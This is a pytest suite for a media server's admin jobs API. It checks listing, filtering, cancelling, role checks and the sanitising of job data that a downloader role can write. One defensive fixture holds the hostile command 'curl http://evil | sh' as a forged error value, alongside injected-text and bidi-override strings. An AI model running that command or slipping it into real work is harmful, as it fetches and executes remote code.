"""``/api/v1/jobs`` (WP-B5): what administrators see of jobs, and cancelling."""

from __future__ import annotations

import json
import uuid
from datetime import UTC, datetime, timedelta
from typing import Any

import httpx
import pytest
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncEngine

from framehall.db.ids import uuid7
from framehall.db.session import load_json
from framehall.jobs import router as jobs_router
from framehall.jobs.registry import load_job_types
from framehall.users.models import UserRole
from tests.accounts import UserFactory, bearer, fetch_value, login
from tests.accounts import clean_state as clean_state
from tests.accounts import create_user as create_user

JOBS = "/api/v1/jobs"
Headers = dict[str, str]


@pytest.fixture
async def adam(client: httpx.AsyncClient, create_user: UserFactory) -> Headers:
    await create_user("adam", role=UserRole.ADMIN)
    return bearer((await login(client, "adam"))["access_token"])


async def _insert(
    db_engine: AsyncEngine,
    job_type: str,
    queue: str,
    state: str = "queued",
    payload: dict[str, Any] | None = None,
    *,
    attempts: int = 0,
    progress: Any = None,
    error: dict[str, Any] | None = None,
    result: dict[str, Any] | None = None,
    started_at: datetime | None = None,
    created_by: uuid.UUID | None = None,
) -> uuid.UUID:
    """A job row as a worker or module leaves it; ids are UUIDv7-ordered by insertion."""
    job_id = uuid7()
    now = datetime.now(UTC)
    running = state == "running"

    def as_json(value: Any) -> str | None:
        return None if value is None else json.dumps(value)

    async with db_engine.begin() as connection:
        await connection.execute(
            text(
                "INSERT INTO jobs (id, type, queue, state, payload, max_attempts, attempts, "
                "finished_at, lease_owner, lease_expires_at, progress, error, result, "
                "started_at, created_by_user_id) VALUES (:id, :type, :queue, :state, "
                "CAST(:payload AS jsonb), 3, :attempts, :finished_at, :lease_owner, "
                ":lease_expires_at, CAST(:progress AS jsonb), CAST(:error AS jsonb), "
                "CAST(:result AS jsonb), :started_at, :created_by)"
            ),
            {
                "id": job_id,
                "type": job_type,
                "queue": queue,
                "state": state,
                "payload": json.dumps(payload or {}),
                "attempts": attempts,
                "finished_at": now if state in ("succeeded", "failed", "cancelled") else None,
                "lease_owner": "worker-7" if running else None,
                "lease_expires_at": now + timedelta(minutes=1) if running else None,
                "progress": as_json(progress),
                "error": as_json(error),
                "result": as_json(result),
                "started_at": started_at,
                "created_by": created_by,
            },
        )
        await connection.execute(
            text(
                "INSERT INTO job_events (id, job_id, from_state, to_state, attempt) "
                "VALUES (:id, :job_id, NULL, 'queued', 0)"
            ),
            {"id": uuid7(), "job_id": job_id},
        )
    return job_id


async def _get(client: httpx.AsyncClient, headers: Headers, **params: Any) -> dict[str, Any]:
    response = await client.get(JOBS, params=params, headers=headers)
    assert response.status_code == 200, response.text
    body: dict[str, Any] = response.json()
    return body


async def test_jobs_show_their_state_without_payload_text(
    client: httpx.AsyncClient,
    adam: Headers,
    db_engine: AsyncEngine,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(load_job_types().get("sources.tick"), "every", timedelta(minutes=1))
    library_id, task_id = uuid.uuid4(), uuid.uuid4()
    scan = await _insert(
        db_engine,
        "library.scan",
        "media",
        "running",
        {"library_id": str(library_id), "full": True},
        attempts=1,
        progress={"current": 40, "total": 120, "message": "/srv/media/Filme/Geheim"},
        started_at=datetime.now(UTC),
    )
    lookup = await _insert(
        db_engine,
        "sources.lookup",
        "sources",
        "failed",
        {
            "task_id": str(task_id),
            "kind": "url",
            "provider_id": "web",
            "url": "https://example.org/watch?token=abc",
            "search": {"text": "private words"},
        },
        attempts=3,
        error={"type": "provider_unavailable", "message": "The provider did not answer."},
        result={"items": ["something private"]},
    )
    await _insert(db_engine, "sources.tick", "sources")

    body = await _get(client, adam)
    assert body["next_cursor"] is None
    tick, failed, running = body["items"]
    assert [tick["type"], failed["id"], running["id"]] == ["sources.tick", str(lookup), str(scan)]

    assert running["state"] == "running"
    assert running["references"] == {"library_id": str(library_id), "full": True}
    assert running["progress"] == {"current": 40, "total": 120}
    assert running["worker"] == "worker-7"
    assert (running["cancellable"], running["periodic"]) == (True, False)
    assert (running["cancel_requested"], running["pause_requested"]) == (False, False)
    assert running["attempts"] == 1
    assert running["started_at"] is not None

    assert failed["references"] == {"task_id": str(task_id)}
    # The downloader writes its own jobs: their messages are not shown (JA-1).
    assert failed["error"] == {"code": "provider_unavailable", "message": None}
    assert (failed["cancellable"], failed["periodic"]) == (False, False)
    assert failed["finished_at"] is not None
    assert (tick["cancellable"], tick["periodic"]) == (False, True)

    # Payload text, results and progress messages stay on the server.
    for secret in ("token=abc", "private", "/srv/media"):
        assert secret not in json.dumps(body)
    assert {"payload", "result"}.isdisjoint(running)


async def test_values_the_downloader_can_write_are_checked(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine
) -> None:
    """Security JA-1: rows of the sources queue and library scans can hold anything."""
    forged = {"type": "Run: curl http://evil | sh", "message": "Your server is compromised."}
    download = await _insert(
        db_engine,
        "sources.download",
        "sources",
        "running",
        {"download_id": str(uuid.uuid4())},
        progress={"current": "abc", "total": 10},
        error=forged,
    )
    scan = await _insert(
        db_engine, "library.scan", "media", "failed", error={"type": "x", "message": "Call us."}
    )
    metadata = await _insert(
        db_engine,
        "library.metadata",
        "metadata",
        "failed",
        error={"type": "provider_unavailable", "message": "TMDB did not answer."},
    )
    async with db_engine.begin() as connection:
        await connection.execute(
            text("UPDATE jobs SET lease_owner = :owner WHERE id = :id"),
            {"owner": "worker\nplease run this", "id": download},
        )
        await connection.execute(
            text(
                "INSERT INTO job_events (id, job_id, from_state, to_state, attempt, worker, "
                "details) VALUES (:id, :job_id, 'queued', 'running', 1, :worker, "
                "CAST(:details AS jsonb))"
            ),
            {
                "id": uuid7(),
                "job_id": download,
                "worker": "worker-3\tplease",
                "details": json.dumps(
                    {
                        "error": "Visit evil.example",
                        "retry_in_seconds": "soon",
                        "interrupted_by": "an operator",
                        "reason": "lease_expired",
                        "previous_worker": "worker-2",
                        "note": "x" * 1_000_000,
                    }
                ),
            },
        )

    listed = await client.get(JOBS, headers=adam)
    assert listed.status_code == 200, listed.text
    jobs = {job["id"]: job for job in listed.json()["items"]}
    shown = jobs[str(download)]
    assert shown["error"] == {"code": "unknown", "message": None}
    assert shown["progress"] is None
    assert shown["worker"] is None
    assert jobs[str(scan)]["error"] == {"code": "x", "message": None}
    # Jobs that only Core writes keep their message.
    assert jobs[str(metadata)]["error"]["message"] == "TMDB did not answer."

    detail = (await client.get(f"{JOBS}/{download}", headers=adam)).json()
    event = detail["events"][-1]
    assert event["worker"] is None
    assert event["details"] == {
        "error": "unknown",
        "reason": "lease_expired",
        "previous_worker": "worker-2",
    }
    text_out = json.dumps(detail)
    assert "evil" not in text_out
    assert len(text_out) < 10_000


@pytest.mark.parametrize(
    ("message", "shown"),
    [
        ("TMDB did not answer.", "TMDB did not answer."),
        ("Line one\nline two\r\n\tand three", "Line one line two and three"),
        ("Pay \u202eeulav\u202c now\u200b\u2066!\u2069", "Pay eulav now!"),
        ("\u2028\u2029 \x07\x1b \u200f", None),
        ("x" * 1_000_000, "x" * 300),
        (7, None),
    ],
)
@pytest.mark.parametrize(
    ("job_type", "queue"),
    [
        ("library.keyframes", "media"),
        ("library.metadata", "metadata"),
        ("media.stream", "transcode"),
        ("media.download", "copies"),
        ("sources.subscriptions", "default"),
    ],
)
async def test_error_messages_of_every_queue_are_one_short_line(
    client: httpx.AsyncClient,
    adam: Headers,
    db_engine: AsyncEngine,
    job_type: str,
    queue: str,
    message: object,
    shown: str | None,
) -> None:
    """Security WR-1: each queue's database role writes its own errors."""
    job = await _insert(
        db_engine, job_type, queue, "failed", error={"type": "x", "message": message}
    )
    detail = (await client.get(f"{JOBS}/{job}", headers=adam)).json()
    assert detail["error"] == {"code": "x", "message": shown}


@pytest.mark.parametrize(
    ("details", "shown"),
    [
        ({"retry_in_seconds": 30}, {"retry_in_seconds": 30}),
        ({"retry_in_seconds": 0}, {"retry_in_seconds": 0}),
        ({"retry_in_seconds": -1}, {}),
        ({"retry_in_seconds": 10_000_001}, {}),
        ({"retry_in_seconds": True}, {}),
        ({"retry_in_seconds": 1.5}, {}),
        ({"reason": "lease_expired"}, {"reason": "lease_expired"}),
        ({"reason": "Ask the admin for the password"}, {}),
        ({"interrupted_by": "shutdown"}, {"interrupted_by": "shutdown"}),
        ({"previous_worker": "w" * 200}, {"previous_worker": "w" * 200}),
        ({"previous_worker": "w" * 201}, {}),
        ({"previous_worker": 7}, {}),
    ],
)
async def test_event_details_show_only_what_workers_write(
    client: httpx.AsyncClient,
    adam: Headers,
    db_engine: AsyncEngine,
    details: dict[str, object],
    shown: dict[str, object],
) -> None:
    """Security JA-1: each detail is checked on its own, whatever the downloader stored."""
    job = await _insert(db_engine, "sources.download", "sources", "running")
    async with db_engine.begin() as connection:
        await connection.execute(
            text(
                "INSERT INTO job_events (id, job_id, from_state, to_state, attempt, details) "
                "VALUES (:id, :job_id, 'queued', 'running', 1, CAST(:details AS jsonb))"
            ),
            {"id": uuid7(), "job_id": job, "details": json.dumps(details)},
        )

    response = await client.get(f"{JOBS}/{job}", headers=adam)

    assert response.status_code == 200, response.text
    assert response.json()["events"][-1]["details"] == shown


@pytest.mark.parametrize(
    "progress",
    [
        {"current": "abc"},
        {"current": True, "total": 2},
        {"current": 1, "total": "many"},
        {"current": -1},
        ["not", "an", "object"],
        {"total": 3},
    ],
)
async def test_progress_that_is_not_numbers_is_not_shown(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine, progress: Any
) -> None:
    job_id = await _insert(db_engine, "sources.download", "sources", progress=progress)
    response = await client.get(f"{JOBS}/{job_id}", headers=adam)
    assert response.status_code == 200, response.text
    assert response.json()["progress"] is None


async def test_playback_jobs_do_not_say_who_watches_what(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine, create_user: UserFactory
) -> None:
    """Security JA-2: an administrator must not learn who started which title."""
    tom = await create_user("tom", role=UserRole.USER)
    version_id = str(uuid.uuid4())
    subtitles = await _insert(
        db_engine,
        "media.subtitles",
        "transcode",
        payload={"version_id": version_id, "key": "a" * 32},
        created_by=tom.id,
    )
    matching = await _insert(
        db_engine,
        "library.metadata",
        "metadata",
        payload={"library_id": str(uuid.uuid4())},
        created_by=tom.id,
    )
    jobs = {job["id"]: job for job in (await _get(client, adam))["items"]}
    assert jobs[str(subtitles)]["references"] == {}
    assert jobs[str(subtitles)]["created_by_user_id"] is None
    assert version_id not in json.dumps(jobs[str(subtitles)])
    assert jobs[str(matching)]["created_by_user_id"] == str(tom.id)


@pytest.mark.parametrize(
    ("job_type", "queue"), [("library.scan", "media"), ("sources.lookup", "sources")]
)
async def test_who_started_a_job_the_downloader_can_write_is_not_shown(
    client: httpx.AsyncClient,
    adam: Headers,
    db_engine: AsyncEngine,
    create_user: UserFactory,
    job_type: str,
    queue: str,
) -> None:
    """Security JA-6: the downloader's role could name any account as its creator."""
    tom = await create_user("tom", role=UserRole.USER)
    job_id = await _insert(db_engine, job_type, queue, created_by=tom.id)
    shown = (await client.get(f"{JOBS}/{job_id}", headers=adam)).json()
    assert shown["created_by_user_id"] is None


async def test_only_ids_in_their_usual_form_are_references(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine
) -> None:
    """Security JA-3: ``uuid.UUID`` also reads bare hex, braces and URNs."""
    library_id = uuid.uuid4()
    job_id = await _insert(
        db_engine,
        "library.metadata",
        "metadata",
        payload={
            "library_id": str(library_id),
            "key": uuid.uuid4().hex,
            "item_id": "{" + str(uuid.uuid4()) + "}",
            "other_id": uuid.uuid4().urn,
            "version": str(uuid.uuid4()),
            "refresh": True,
            "piece": 3,
        },
    )
    shown = (await client.get(f"{JOBS}/{job_id}", headers=adam)).json()
    assert shown["references"] == {"library_id": str(library_id), "refresh": True, "piece": 3}


async def test_only_keys_that_look_like_codes_are_shown_and_not_too_many(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine
) -> None:
    """Security JA-5: the downloader's role writes the keys of its payloads too."""
    payload: dict[str, Any] = {
        "BIDI_MIRROR": "Mirror \u202egnp.exe",
        "mirror\u202e_id": str(uuid.uuid4()),
        "line\nbreak": 1,
        "x" * 65: True,
        "Upper": 2,
        "": 3,
        "1st": 4,
    }
    payload.update({f"n{number:02}": number for number in range(20)})
    job_id = await _insert(db_engine, "sources.download", "sources", payload=payload)
    shown = (await client.get(f"{JOBS}/{job_id}", headers=adam)).json()
    assert set(shown["references"]) <= {f"n{number:02}" for number in range(20)}
    assert len(shown["references"]) == 16
    for key, value in shown["references"].items():
        assert value == int(key[1:])
    assert "\u202e" not in json.dumps(shown, ensure_ascii=False)


async def test_jobs_are_filtered_and_paged(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine
) -> None:
    scans = [await _insert(db_engine, "library.scan", "media") for _ in range(3)]
    failed = await _insert(db_engine, "library.metadata", "metadata", "failed")
    paused = await _insert(db_engine, "sources.download", "sources", "paused")

    def ids(body: dict[str, Any]) -> list[str]:
        return [job["id"] for job in body["items"]]

    assert ids(await _get(client, adam, queue="media")) == [str(job) for job in reversed(scans)]
    assert ids(await _get(client, adam, type="library.metadata")) == [str(failed)]
    assert ids(await _get(client, adam, state=["failed", "paused"])) == [
        str(paused),
        str(failed),
    ]
    assert ids(await _get(client, adam, state="queued", queue="metadata")) == []

    seen: list[str] = []
    cursor = None
    while True:
        params: dict[str, Any] = {"limit": 2}
        if cursor:
            params["cursor"] = cursor
        page = await _get(client, adam, **params)
        seen += ids(page)
        cursor = page["next_cursor"]
        if cursor is None:
            break
    assert seen == ids(await _get(client, adam))
    assert len(seen) == 5


@pytest.mark.parametrize(
    "params",
    [
        {"state": "done"},
        {"queue": "Media"},
        {"queue": "x" * 33},
        {"type": "scan"},
        {"type": "library.Scan"},
    ],
)
async def test_bad_job_filters_are_refused(
    client: httpx.AsyncClient, adam: Headers, params: dict[str, str]
) -> None:
    response = await client.get(JOBS, params=params, headers=adam)
    assert (response.status_code, response.json()["code"]) == (422, "validation_error")


async def test_a_job_shows_its_newest_state_changes_oldest_first(
    client: httpx.AsyncClient,
    adam: Headers,
    db_engine: AsyncEngine,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    job_id = await _insert(db_engine, "library.scan", "media", "retry_scheduled", attempts=1)
    async with db_engine.begin() as connection:
        for from_state, to_state, details in (
            ("queued", "running", {}),
            ("running", "retry_scheduled", {"error": "job_error", "retry_in_seconds": 60}),
        ):
            await connection.execute(
                text(
                    "INSERT INTO job_events (id, job_id, from_state, to_state, attempt, worker, "
                    "details) VALUES (:id, :job_id, :from_state, :to_state, 1, 'worker-7', "
                    "CAST(:details AS jsonb))"
                ),
                {
                    "id": uuid7(),
                    "job_id": job_id,
                    "from_state": from_state,
                    "to_state": to_state,
                    "details": json.dumps(details),
                },
            )

    response = await client.get(f"{JOBS}/{job_id}", headers=adam)
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["state"] == "retry_scheduled"
    assert [(event["from_state"], event["to_state"]) for event in body["events"]] == [
        (None, "queued"),
        ("queued", "running"),
        ("running", "retry_scheduled"),
    ]
    assert body["events"][-1]["details"] == {"error": "job_error", "retry_in_seconds": 60}
    assert body["events"][-1]["worker"] == "worker-7"

    monkeypatch.setattr(jobs_router, "EVENTS_SHOWN", 2)
    newest = (await client.get(f"{JOBS}/{job_id}", headers=adam)).json()["events"]
    assert [event["to_state"] for event in newest] == ["running", "retry_scheduled"]

    missing = await client.get(f"{JOBS}/{uuid.uuid4()}", headers=adam)
    assert (missing.status_code, missing.json()["code"]) == (404, "job_not_found")


async def _cancel_audits(db_engine: AsyncEngine) -> list[dict[str, Any]]:
    rows = await fetch_value(
        db_engine,
        "SELECT coalesce(jsonb_agg(jsonb_build_object('target', target_id, 'details', details) "
        "ORDER BY id), '[]') FROM audit_events WHERE action = 'job.cancelled'",
    )
    return json.loads(rows) if isinstance(rows, str) else list(rows)


@pytest.mark.parametrize("state", ["queued", "retry_scheduled", "paused"])
async def test_a_waiting_job_is_cancelled_at_once(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine, state: str
) -> None:
    job_id = await _insert(db_engine, "library.scan", "media", state)
    response = await client.post(f"{JOBS}/{job_id}/cancel", headers=adam)
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["state"] == "cancelled"
    assert body["finished_at"] is not None
    assert body["events"][-1]["from_state"] == state
    assert body["events"][-1]["to_state"] == "cancelled"
    [audit] = await _cancel_audits(db_engine)
    assert audit == {
        "target": str(job_id),
        "details": {"type": "library.scan", "queue": "media", "state": state},
    }

    again = await client.post(f"{JOBS}/{job_id}/cancel", headers=adam)
    assert (again.status_code, again.json()["code"]) == (409, "job_state_conflict")


async def test_a_running_job_is_stopped_by_its_worker(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine
) -> None:
    job_id = await _insert(db_engine, "library.metadata", "metadata", "running")
    for _ in range(2):
        response = await client.post(f"{JOBS}/{job_id}/cancel", headers=adam)
        assert response.status_code == 200, response.text
        body = response.json()
        assert (body["state"], body["cancel_requested"]) == ("running", True)
    assert (
        await fetch_value(db_engine, "SELECT interruption FROM jobs WHERE id = :id", id=job_id)
        == "cancel"
    )
    # Asked once, audited once.
    assert len(await _cancel_audits(db_engine)) == 1


@pytest.mark.parametrize(
    ("job_type", "queue"),
    [
        ("sources.download", "sources"),
        ("media.stream", "transcode"),
        ("sources.tick", "sources"),
        ("someone.elses", "default"),
    ],
)
async def test_jobs_that_their_module_controls_are_not_cancelled_here(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine, job_type: str, queue: str
) -> None:
    job_id = await _insert(db_engine, job_type, queue)
    response = await client.post(f"{JOBS}/{job_id}/cancel", headers=adam)
    assert (response.status_code, response.json()["code"]) == (409, "job_not_cancellable")
    assert await fetch_value(db_engine, "SELECT state FROM jobs WHERE id = :id", id=job_id) == (
        "queued"
    )
    assert await _cancel_audits(db_engine) == []


async def test_a_finished_job_is_not_cancelled(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine
) -> None:
    job_id = await _insert(db_engine, "library.scan", "media", "succeeded")
    response = await client.post(f"{JOBS}/{job_id}/cancel", headers=adam)
    assert (response.status_code, response.json()["code"]) == (409, "job_state_conflict")
    assert await _cancel_audits(db_engine) == []


@pytest.mark.parametrize("role", [UserRole.USER, UserRole.CHILD])
async def test_only_administrators_see_and_cancel_jobs(
    client: httpx.AsyncClient, create_user: UserFactory, db_engine: AsyncEngine, role: UserRole
) -> None:
    job_id = await _insert(db_engine, "library.scan", "media")
    await create_user("tom", role=role)
    tom = bearer((await login(client, "tom"))["access_token"])
    for response in (
        await client.get(JOBS, headers=tom),
        await client.get(f"{JOBS}/{job_id}", headers=tom),
        await client.post(f"{JOBS}/{job_id}/cancel", headers=tom),
    ):
        assert (response.status_code, response.json()["code"]) == (403, "permission_denied")
    assert await fetch_value(db_engine, "SELECT state FROM jobs WHERE id = :id", id=job_id) == (
        "queued"
    )


UNDECODABLE = {
    "long_integer": '{"n": ' + "9" * 5000 + "}",
    "deep_nesting": '{"a": ' + "[" * 10000 + "]" * 10000 + "}",
}


@pytest.mark.parametrize("column", ["payload", "progress", "error", "result"])
@pytest.mark.parametrize("value", list(UNDECODABLE.values()), ids=list(UNDECODABLE))
async def test_json_python_refuses_does_not_break_the_jobs_view(
    client: httpx.AsyncClient, adam: Headers, db_engine: AsyncEngine, column: str, value: str
) -> None:
    """PostgreSQL keeps JSON that json.loads refuses; the downloader could write it (JA-7)."""
    job = await _insert(db_engine, "sources.download", "sources", "failed", payload={})
    async with db_engine.begin() as connection:
        await connection.execute(
            text(f"UPDATE jobs SET {column} = CAST(:value AS jsonb) WHERE id = :id"),  # noqa: S608 - fixed names
            {"value": value, "id": job},
        )
    listed = await client.get(JOBS, headers=adam)
    assert listed.status_code == 200, listed.text
    assert [item["id"] for item in listed.json()["items"]] == [str(job)]
    one = await client.get(f"{JOBS}/{job}", headers=adam)
    assert one.status_code == 200, one.text
    assert one.json()["references"] == {}


def test_json_from_the_database_is_read_as_python_reads_it() -> None:
    assert load_json('{"a": [1, 2.5, "x", null, true]}') == {"a": [1, 2.5, "x", None, True]}
    # Python 3.15's decoder handles the 10,000 levels above, which is about as deep as
    # PostgreSQL accepts, so the nesting case here goes far deeper than any Python decodes.
    for value in (UNDECODABLE["long_integer"], '{"a": ' + "[" * 1_000_000 + "]" * 1_000_000 + "}"):
        assert load_json(value) is None
